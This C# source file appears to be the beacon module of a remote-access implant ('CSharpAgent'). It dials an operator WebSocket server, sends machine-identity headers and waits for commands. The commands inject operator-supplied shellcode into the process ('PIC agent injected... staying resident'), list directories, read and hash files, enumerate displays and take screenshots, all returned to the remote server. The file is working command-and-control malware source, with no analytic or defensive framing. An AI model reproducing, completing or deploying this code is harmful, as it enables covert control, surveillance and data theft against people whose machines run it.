using System;
using System.Text;

namespace CSharpAgent
{
    internal static class Beacon
    {
        /// <summary>One clock for a whole dial (<see cref="DialPlan.DialBudgetMs"/>): the edge
        /// addresses, the resolver, the final connect — ONE pass under it.</summary>
        private const int DialTimeoutMs = DialPlan.DialBudgetMs;
        private const int ReceiveSliceMs = 60000;   // idle Receive budget - a plain Timeout leaves the session up
        private const int SendTimeoutMs = 30000;

        /// <summary>What this process remembers about the listener between its dials: the edge
        /// address that carried a session goes first on the next dial.</summary>
        private static readonly DialMemory DialMemory = new DialMemory();

        internal static void Run(string beaconUrl)
        {
            Logger.Info("[3] Beacon.Run entered - WebSocket agent over the raw socket channel (ws:// plain, wss:// over the ported TLS 1.3 client)");
 
            if (!beaconUrl.StartsWith("ws://", StringComparison.OrdinalIgnoreCase) &&
                !beaconUrl.StartsWith("wss://", StringComparison.OrdinalIgnoreCase))
            {
                Logger.Error("[exit] H_URL is not a ws:// or wss:// URL - this breed speaks the WebSocket beacon only");
                return;
            }

            var headers = Identity.Build();
            var uuid = "";
            for (var i = 0; i < headers.Length; i++)
                if (headers[i][0] == "X-Device-Id") uuid = headers[i][1];
            Logger.Info("beaconing to " + beaconUrl + " as " + (uuid != "" ? uuid : "an unidentified machine"));
#if DEBUG
            // [4] - if [3] logged and this never does, Identity.Build threw (WMI/registry
            // access on the box) and the TypeInitializationException killed the process.
            // The OMITTED:… note names the header whose raw value carried wire-unsafe
            // bytes.
            Logger.Info("[4] identity - headers built, beaconing as {0}{1}",
                uuid != "" ? uuid : "AN UNIDENTIFIED MACHINE (empty X-Device-Id)",
                Identity.LastCleaningNote != "" ? " | " + Identity.LastCleaningNote : "");
#endif

            var connector = new AgentConnector();
            var resolver = new DohResolver(connector);

            var attempt = 0;
            while (true)
            {
                attempt++;

                var identity = Identity.Build();
                var upgrade = new HttpHeaders();
                for (var i = 0; i < identity.Length; i++)
                    upgrade.Add(identity[i][0], WireValue(identity[i][1]));

                // A NAME is dialled through the edge addresses first and resolved only when none
                // of them serves it; an address literal or a loopback name is dialled directly.
                // One pass under one clock: when it fails the dial is over, and so is this agent.
                WebSocketClient client;
                var code = WebSocketClient.Connect(beaconUrl, connector, resolver, upgrade, DialMemory, DialTimeoutMs, out client);
                if (code != NetError.Ok)
                {
                    Logger.Error("[exit] dial #{0} failed ({1}) - one pass under its {2} s clock, no retry loop", attempt, code.ToString(), DialTimeoutMs / 1000);
#if DEBUG
                    if (code == NetError.ResolveFailed)
                        Logger.Info("[exit] resolve - no edge address served the name and the DoH bootstrap (TLS to one.one.one.one / dns.google) failed; an address literal needs neither");
                    else if (code == NetError.Timeout)
                        Logger.Info("[exit] clock - the dial's clock ran out before any address completed the upgrade");
#endif
                    return;
                }
                Logger.Info("[5] ws session #{0} open - upgrade accepted, {1} identity headers shipped", attempt, identity.Length);

                var messages = 0;
                while (true)
                {
                    byte[] message;
                    var read = client.Receive(ReceiveSliceMs, out message);
                    if (read == NetError.Timeout) continue; // idle slice expired with no bytes - session stays up
                    if (read != NetError.Ok)
                    {
                        Logger.Error("[exit] ws session #{0} read failed ({1}) after {2} messages - session down", attempt, read.ToString(), messages);
                        break;
                    }
                    if (message.Length < 1)
                    {
                        Logger.Error("[exit] ws session #{0} got an empty message after {1} messages - session down", attempt, messages);
                        break;
                    }

                    messages++;
#if DEBUG
                    Logger.Info("[cmd] 0x{0:X2} - command message, {1} bytes, corrId {2}",
                        message[0], message.Length,
                        message.Length >= 5 ? BinaryReader.ReadU32(message, 1) : 0);
#endif
                    if (messages == 1)
                        Logger.Info("[6] ws session #{0} - first command received ({1} bytes)", attempt, message.Length);

                    var reply = Dispatch(message); // Exit never returns from Dispatch
                    if (reply == null) break; // unreachable - Exit kills the process; kept so a null can never wedge the loop
                    var sent = client.Send(reply, SendTimeoutMs);
                    if (sent != NetError.Ok)
                    {
                        Logger.Error("[exit] ws session #{0} reply failed ({1}) after {2} messages - session down", attempt, sent.ToString(), messages);
                        break;
                    }
                    if (messages == 1)
                        Logger.Info("[7] ws session #{0} - first reply sent ({1} bytes), session established", attempt, reply.Length);
                }

                ListingCursors.Default.CloseAll();
                client.Close(); // no-op when the channel already Failed - required on the empty-message path
                Logger.Info("ws session #{0} ended after {1} messages - reconnecting with a fresh identity block", attempt, messages);
            }
        }


        private static string WireValue(string value)
        {
            var cleaned = value.ToCharArray();
            for (var i = 0; i < cleaned.Length; i++)
            {
                var c = cleaned[i];
                cleaned[i] = c >= ' ' && c <= '~' ? c : '?';
            }
            return new string(cleaned);
        }

        private static byte[] Dispatch(byte[] command)
        {
            var corrId = command.Length >= 5 ? BinaryReader.ReadU32(command, 1) : 0;
            if (command.Length == 0) return Reply(2, 0);
            if (command[0] == 10)
            {
                Logger.Error("[exit] cmd 0x0A - operator Exit, Environment.Exit(0) kills this process now");
                Environment.Exit(0);
                return null; // unreachable - Exit never returns
            }
            if (command[0] == 12)
            {
                try
                {
                    var binLen = command.Length >= 9 ? (int)BinaryReader.ReadU32(command, 5) : 0;
                    if (binLen <= 0 || binLen > command.Length - 9)
                    {
                        Logger.Error("[exit] 0x0C - bad or missing payload length, replying status 1 (nothing to inject)");
                        return Reply(1, corrId); // no/short payload ⇒ nothing to inject
                    }
                    var payload = new byte[binLen];
                    Array.Copy(command, 9, payload, 0, binLen);
                    var start = 9 + binLen;
                    while (start < command.Length)
                    {
                        var nl = Array.IndexOf(command, (byte)'\n', start);
                        var end = nl < 0 ? command.Length : nl;
                        var line = Encoding.ASCII.GetString(command, start, end - start).TrimEnd('\r');
                        var eq = line.IndexOf('=');
                        if (eq > 0)
                            Environment.SetEnvironmentVariable(line.Substring(0, eq), line.Substring(eq + 1),
                                EnvironmentVariableTarget.Process);
                        if (nl < 0) break;
                        start = nl + 1;
                    }

                    Logger.Info("[0x0C] inject - payload {0} bytes taken from the command, calling ShellcodeRunner.RunPayload", payload.Length);
                    ShellcodeRunner.RunPayload(payload);

                    Logger.Info("[0x0C] done - PIC agent injected into this process, staying resident, replying status 0");
                    return Reply(0, corrId);
                }
#if DEBUG
                catch (Exception ex)
                {
                    Logger.Error("[exit] 0x0C failed {0}", ex.Message);
                    return Reply(1, corrId);
                }
#else
                catch (Exception)
                {
                    return Reply(1, corrId);
                }
#endif
            }
            if(command[0] == 5 || command[0]==6 || command[0] == 7)
            {
                try
                {
                    byte[] body;
                    if(command[0] == 5)
                    {
                        byte[] listingBody;
                        return ReplyWithBody(FileSystemCommands.ListDirectory(command, out listingBody), corrId, listingBody);
                    }
                    else
                    {
                        if (command.Length < 5 + 16 + 2)
                            return Reply(1, corrId);
                        var path = FileSystemCommands.DecodePath(command, 5 + 16);
                        if (path == null)
                            body = null;
                        else if (command[0] == 6)
                            body = FileSystemCommands.GetFileContent(path,
                                BinaryReader.ReadU64(command, 5 + 8),
                                BinaryReader.ReadU64(command, 5));
                        else
                            body = FileSystemCommands.GetFileChunkHash(path,
                                BinaryReader.ReadU64(command, 5 + 8),
                                BinaryReader.ReadU64(command, 5));
                    }
                    if (body == null)
                        Logger.Error("[fs] 0x0{0} filesystem operation failed - replying status 1 (path/open/read/encode failure; see Fs.cs)", command[0]);
                    return body == null ? Reply(1, corrId) : ReplyWithBody(0, corrId, body);
                }

                catch (Exception ex)
                {
#if DEBUG
                    Logger.Error("[exit] fs 0x0{0} threw {1}", command[0], ex.Message);
#endif
                    return Reply(1, corrId);
                }
            }
            if (command[0] == 8 || command[0] == 9)
            {
                try
                {
                    byte[] body;
                    if (command[0] == 8)
                        body = ScreenCommands.GetDisplays();
                    else
                        body = ScreenCommands.GetScreenshot(command);
                    if (body == null)
                        Logger.Error("[screen] 0x0{0} screen operation failed - replying status 1 (enumerate/capture/encode failure)", command[0]);
                    return body == null ? Reply(1, corrId) : ReplyWithBody(0, corrId, body);
                }

                catch (Exception ex)
                {
#if DEBUG
                    Logger.Error("[exit] screen 0x0{0} threw {1}", command[0], ex.Message);
#endif
                    return Reply(1, corrId);
                }
            }
            return Reply(2, corrId);
        }

        /// <summary>Build a reply frame: [status:u32le][corrId:u32le].</summary>
        private static byte[] Reply(uint status, uint corrId)
        {
            var frame = new byte[8];
            BinaryWriter.WriteU32(frame, 0, status);
            BinaryWriter.WriteU32(frame, 4, corrId);
            return frame;
        }

        private static byte[] ReplyWithBody(uint status, uint corrId, byte[] body)
        {
            var frame = new byte[8 + body.Length];
            BinaryWriter.WriteU32(frame, 0, status);
            BinaryWriter.WriteU32(frame, 4, corrId);
            Buffer.BlockCopy(body, 0, frame, 8, body.Length);
            return frame;
        }
    }
}
